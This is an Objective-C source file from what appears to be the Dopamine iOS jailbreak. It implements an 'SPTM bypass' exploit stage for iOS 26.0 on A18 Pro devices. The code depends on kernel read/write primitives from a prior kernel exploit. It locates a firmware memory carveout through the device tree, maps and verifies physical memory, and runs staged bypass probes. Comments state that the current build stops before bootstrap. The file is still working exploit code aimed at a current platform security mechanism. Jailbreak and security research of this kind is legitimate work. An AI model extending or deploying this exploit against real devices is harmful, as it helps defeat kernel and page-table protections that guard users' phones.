//
//  SmartIO.m
//  Dopamine
//
//  SmartIO SPTM bypass (PPL-type plugin) — ADAPTED FOR iOS 26.0 (23A341)
//  Target: A18 Pro (t8140, iPhone17,1/2)
//
//  Changes from 18.6.2:
//    - Carveout verification: structural fallback (patchbay + L1 + watermark)
//      since RTKit version string absent in 26.0
//    - All firmware code VAs updated per shift groups A-D
//    - Watermark fixed: 0x7777777777777700 (was wrong in upstream)
//    - DPSupportedRanges: 26.0 — 26.0.1
//

#import <Foundation/Foundation.h>
#include <IOKit/IOKitLib.h>

#ifdef __cplusplus
extern "C" {
#endif
#include <libjailbreak/libjailbreak.h>

#include "smartio_fw_offsets.h"
#include "smartio_stage.h"

/* smartio_fw_stage.c / smartio_bootstrap.c / smartio_proof.c */
extern int smartio_fw_stage_init(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_fw_stage_probe(void);
extern int smartio_fw_write64(uint64_t pa, uint64_t val);
extern int smartio_physrw_bootstrap(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_phase1_run(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_stage_b_run(void);
extern int smartio_stage_c_run(uint64_t carveout_pa, uint64_t carveout_size);
#ifdef __cplusplus
}
#endif

/* ---------- Phase-1 #1：IODeviceTree:/memorymap 全量 dump（只读） ---------- */
static void smio_print_hex(const uint8_t *b, size_t n)
{
	for (size_t i = 0; i < n; i++) printf("%02x", b[i]);
	printf("\n");
}

static void smio_dump_value(const char *key, CFTypeRef val, int depth)
{
	CFTypeID t = CFGetTypeID(val);
	if (t == CFDataGetTypeID()) {
		CFIndex len = CFDataGetLength((CFDataRef)val);
		const uint8_t *b = CFDataGetBytePtr((CFDataRef)val);
		printf("[P1-1] %s: data len=%llu ", key, (unsigned long long)len);
		smio_print_hex(b, (size_t)(len > 32 ? 32 : len));
		/* 尝试按 u64 数组再解读一遍（memorymap 条目的 base/size 编码待真机确认） */
		if (len >= 16 && len % 8 == 0) {
			printf("[P1-1]   as u64:");
			for (CFIndex i = 0; i + 8 <= len && i < 64; i += 8) {
				uint64_t v;
				memcpy(&v, b + i, 8);
				printf(" 0x%016llx", (unsigned long long)v);
			}
			printf("\n");
		}
	} else if (t == CFDictionaryGetTypeID()) {
		CFIndex cnt = CFDictionaryGetCount((CFDictionaryRef)val);
		printf("[P1-1] %s: dict (%lld keys)\n", key, (long long)cnt);
		if (depth < 1 && cnt > 0 && cnt <= 64) {
			const void *keys[64], *vals[64];
			CFDictionaryGetKeysAndValues((CFDictionaryRef)val, keys, vals);
			for (CFIndex i = 0; i < cnt; i++) {
				char k2[128] = "?";
				CFStringRef ks = (CFStringRef)keys[i];
				if (ks && CFGetTypeID(ks) == CFStringGetTypeID())
					CFStringGetCString(ks, k2, sizeof(k2), kCFStringEncodingUTF8);
				char k3[160];
				snprintf(k3, sizeof(k3), "%s.%s", key, k2);
				smio_dump_value(k3, vals[i], depth + 1);
			}
		}
	} else if (t == CFStringGetTypeID()) {
		char s[256] = "?";
		CFStringGetCString((CFStringRef)val, s, sizeof(s), kCFStringEncodingUTF8);
		printf("[P1-1] %s: str \"%s\"\n", key, s);
	} else if (t == CFNumberGetTypeID()) {
		long long v = 0;
		CFNumberGetValue((CFNumberRef)val, kCFNumberLongLongType, &v);
		printf("[P1-1] %s: num %lld (0x%llx)\n", key, v, (unsigned long long)v);
	} else if (t == CFBooleanGetTypeID()) {
		printf("[P1-1] %s: bool %d\n", key, CFBooleanGetValue((CFBooleanRef)val));
	} else {
		printf("[P1-1] %s: <type %lu>\n", key, (unsigned long)t);
	}
}

static int find_carveout_candidates(uint64_t *out, int max)
{
	int n = 0;
	/* 2026-09-12 离线审计修正：18.6.2 出厂 DeviceTree 里 /memorymap 节点不存在，
	 * 保留内存表在 /chosen/memory-map（属性 MemoryMapReserved-0..15，出厂全零，
	 * iBoot 开机运行时填充真值；编码 = DTMemoryMapRange{u64 paddr, u64 length}，
	 * 与 xnu-11417 DT 结构体逐字节吻合）。运行时节点可能还有 iBoot 动态加的
	 * 命名属性（如 BootKC-*），所以全量 dump。 */
	io_registry_entry_t entry = IORegistryEntryFromPath(MACH_PORT_NULL,
	                                                    "IODeviceTree:/chosen/memory-map");
	if (!entry) {
		printf("[P1-1] IODeviceTree:/chosen/memory-map 不存在（异常：出厂 blob 里有）\n");
		/* 兜底：老路径再试一次 */
		entry = IORegistryEntryFromPath(MACH_PORT_NULL, "IODeviceTree:/memorymap");
		if (!entry) { printf("[P1-1] 兜底 IODeviceTree:/memorymap 也不存在\n"); return 0; }
		printf("[P1-1] 兜底命中 IODeviceTree:/memorymap\n");
	}
	CFMutableDictionaryRef props = NULL;
	if (IORegistryEntryCreateCFProperties(entry, &props, kCFAllocatorDefault, 0) != KERN_SUCCESS || !props) {
		IOObjectRelease(entry);
		return 0;
	}

	CFIndex cnt = CFDictionaryGetCount(props);
	const void *keys[128], *vals[128];
	CFIndex dump = cnt > 128 ? 128 : cnt;
	CFDictionaryGetKeysAndValues(props, keys, vals);
	printf("[P1-1] /chosen/memory-map 共 %lld 个键\n", (long long)cnt);
	for (CFIndex i = 0; i < dump; i++) {
		char key[128] = "?";
		CFStringRef ks = (CFStringRef)keys[i];
		if (ks && CFGetTypeID(ks) == CFStringGetTypeID())
			CFStringGetCString(ks, key, sizeof(key), kCFStringEncodingUTF8);
		smio_dump_value(key, vals[i], 0);

		/* 候选收集：值 = 16 字节 DTMemoryMapRange{u64 paddr, u64 length}（LE）。
		 * 出厂全零、iBoot 运行时填充；非零即候选，由版本串校验兜底。
		 * 属性名不设限（MemoryMapReserved-N 之外 iBoot 可能加命名属性）。 */
		if (n < max && CFGetTypeID(vals[i]) == CFDataGetTypeID()) {
			CFIndex len = CFDataGetLength((CFDataRef)vals[i]);
			if (len == 16) {
				uint64_t paddr, plen;
				memcpy(&paddr, CFDataGetBytePtr((CFDataRef)vals[i]), 8);
				memcpy(&plen, CFDataGetBytePtr((CFDataRef)vals[i]) + 8, 8);
				if (paddr != 0 && (paddr & 0x3FFF) == 0 && plen >= 0x100000) {
					printf("[P1-1cand] %s: PA=0x%016llx len=0x%llx\n",
					       key, (unsigned long long)paddr, (unsigned long long)plen);
					if (plen <= 0x2000000 && n < max) out[n++] = paddr; /* ≤32MiB 才像 carveout */
				}
			}
		}
	}
	CFRelease(props);
	IOObjectRelease(entry);

	/* 附属节点：/chosen/carveout-memory-map（出厂只有 phandle，运行时可能有内容） */
	io_registry_entry_t ce = IORegistryEntryFromPath(MACH_PORT_NULL,
	                                                 "IODeviceTree:/chosen/carveout-memory-map");
	if (ce) {
		CFMutableDictionaryRef cprops = NULL;
		if (IORegistryEntryCreateCFProperties(ce, &cprops, kCFAllocatorDefault, 0) == KERN_SUCCESS && cprops) {
			CFIndex ccnt = CFDictionaryGetCount(cprops);
			const void *ckeys[64], *cvals[64];
			CFIndex cdump = ccnt > 64 ? 64 : ccnt;
			CFDictionaryGetKeysAndValues(cprops, ckeys, cvals);
			printf("[P1-1b] /chosen/carveout-memory-map 共 %lld 个键\n", (long long)ccnt);
			for (CFIndex i = 0; i < cdump; i++) {
				char ckey[128] = "?";
				CFStringRef cks = (CFStringRef)ckeys[i];
				if (cks && CFGetTypeID(cks) == CFStringGetTypeID())
					CFStringGetCString(cks, ckey, sizeof(ckey), kCFStringEncodingUTF8);
				smio_dump_value(ckey, cvals[i], 0);
			}
			CFRelease(cprops);
		}
		IOObjectRelease(ce);
	} else {
		printf("[P1-1b] /chosen/carveout-memory-map 不存在\n");
	}
	return n;
}

static int verify_carveout(uint64_t pa)
{
    /* iOS 26.0: RTKit version string absent — use structural verification.
     * Three checks: (1) patchbay TLV structure, (2) page table L1, (3) watermark.
     * Need ≥2/3 to accept. */
    void *map = NULL;
    if (kmap(pa, FW_IMAGE_SIZE_MAX, &map) != 0 || !map) return 0;

    int checks = 0;

    /* Check 1: patchbay area starts with printable ASCII tag + 4-byte size.
     * TLV format is 4-tag + 4-size + value (confirmed: RTLL entry = 4+4+1 = 9 bytes). */
    uint8_t *pb = (uint8_t *)map + FW_PATCHBAY_VM;
    if (pb[0] >= 'A' && pb[0] <= 'Z' && pb[1] >= 'A' && pb[1] <= 'z') {
        uint32_t tsz = 0;
        memcpy(&tsz, pb + 4, 4);
        if (tsz > 0 && tsz <= 256) {
            printf("[verify] patchbay tag=%.4s size=%u ✓\n", pb, (unsigned int)tsz);
            checks++;
        }
    }

    /* Check 2: page table pool L1[0] is valid table descriptor pointing into carveout */
    uint64_t l1e = *(uint64_t *)((uint8_t *)map + FW_PAGE_TABLES_VM);
    if ((l1e & 3) == 3 && (l1e & PTE_L3_OUT_MASK) >= pa
        && (l1e & PTE_L3_OUT_MASK) < pa + FW_IMAGE_SIZE_MAX) {
        printf("[verify] L1[0]=0x%llx → within carveout ✓\n", (unsigned long long)l1e);
        checks++;
    }

    /* Check 3: at least one thread frame watermark exists */
    for (uint64_t off = 0xE8; off + FRAME_SIZE <= FW_IMAGE_SIZE_MAX; off += 8) {
        if (*(uint64_t *)((uint8_t *)map + off) == FRAME_WATERMARK) {
            printf("[verify] watermark found at +0x%llx ✓\n", (unsigned long long)(off - 0xE8));
            checks++;
            break;
        }
    }

    printf("[verify] structural checks: %d/3 %s\n", checks, checks >= 2 ? "PASS" : "FAIL");
    return checks >= 2;
}

int exploit_init(const char *flavor)
{
    // 前提检查：kernel RW 必须已就位（DarkSword 先跑）
    if (!gPrimitives.kreadbuf || !gPrimitives.kwritebuf) {
        printf("[silentIO] kernel RW primitives 不存在（Kernel exploit 未运行？）\n");
        return -1;
    }

    printf("[silentIO] ===== Phase-1 取证跑开始（全程只读）=====\n");

    uint64_t candidates[8] = {0};
    int ncand = find_carveout_candidates(candidates, 8);
    printf("[silentIO] carveout 候选: %d\n", ncand);

    uint64_t carveout_pa = 0;
    for (int i = 0; i < ncand; i++) {
        printf("[silentIO] 校验候选 #%d: PA=0x%016llx ... ", i, (unsigned long long)candidates[i]);
        if (verify_carveout(candidates[i])) {
            printf("structural match!\n");
            carveout_pa = candidates[i];
            break;
        }
        printf("不匹配\n");
    }

    if (!carveout_pa) {
        printf("[silentIO] carveout 未定位 —— 请把以上 [P1-1] 输出全部发回，据此填实解析\n");
        return -2;
    }

    // 候选命中：跑 Phase-1 探测（P1-2..P1-6，全部只读）
    int r = smartio_phase1_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    printf("[silentIO] Phase-1 probe 返回 %d\n", r);
    printf("[silentIO] 当前构建最高阶段: %d（1=A 只读 2=+B 机制证明 3=+.ips 金标准 4=+窗口能力展示）\n", SMARTIO_MAX_STAGE);

#if SMARTIO_MAX_STAGE >= 2
    if (r == 0) {
        r = smartio_stage_b_run();
        printf("[silentIO] Stage B 返回 %d\n", r);
#if SMARTIO_MAX_STAGE >= 3
        if (r == 0) {
            r = smartio_stage_c_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
            printf("[silentIO] Stage C 返回 %d\n", r);
        }
#endif
    }
#endif

    printf("[silentIO] 验证跑到此为止 —— 不接 physrw_pte、不跑 bootstrap、不建立任何越狱状态\n");
    return -2; // 刻意中止：这是结构性杀开关，Dopamine 流程在 bootstrap 前整体终止
}

int exploit_deinit(void)
{
    // v1：SPTM bypass 建立后不撤销（bootstrap 进程/jbd 常驻）。
    return 0;
}
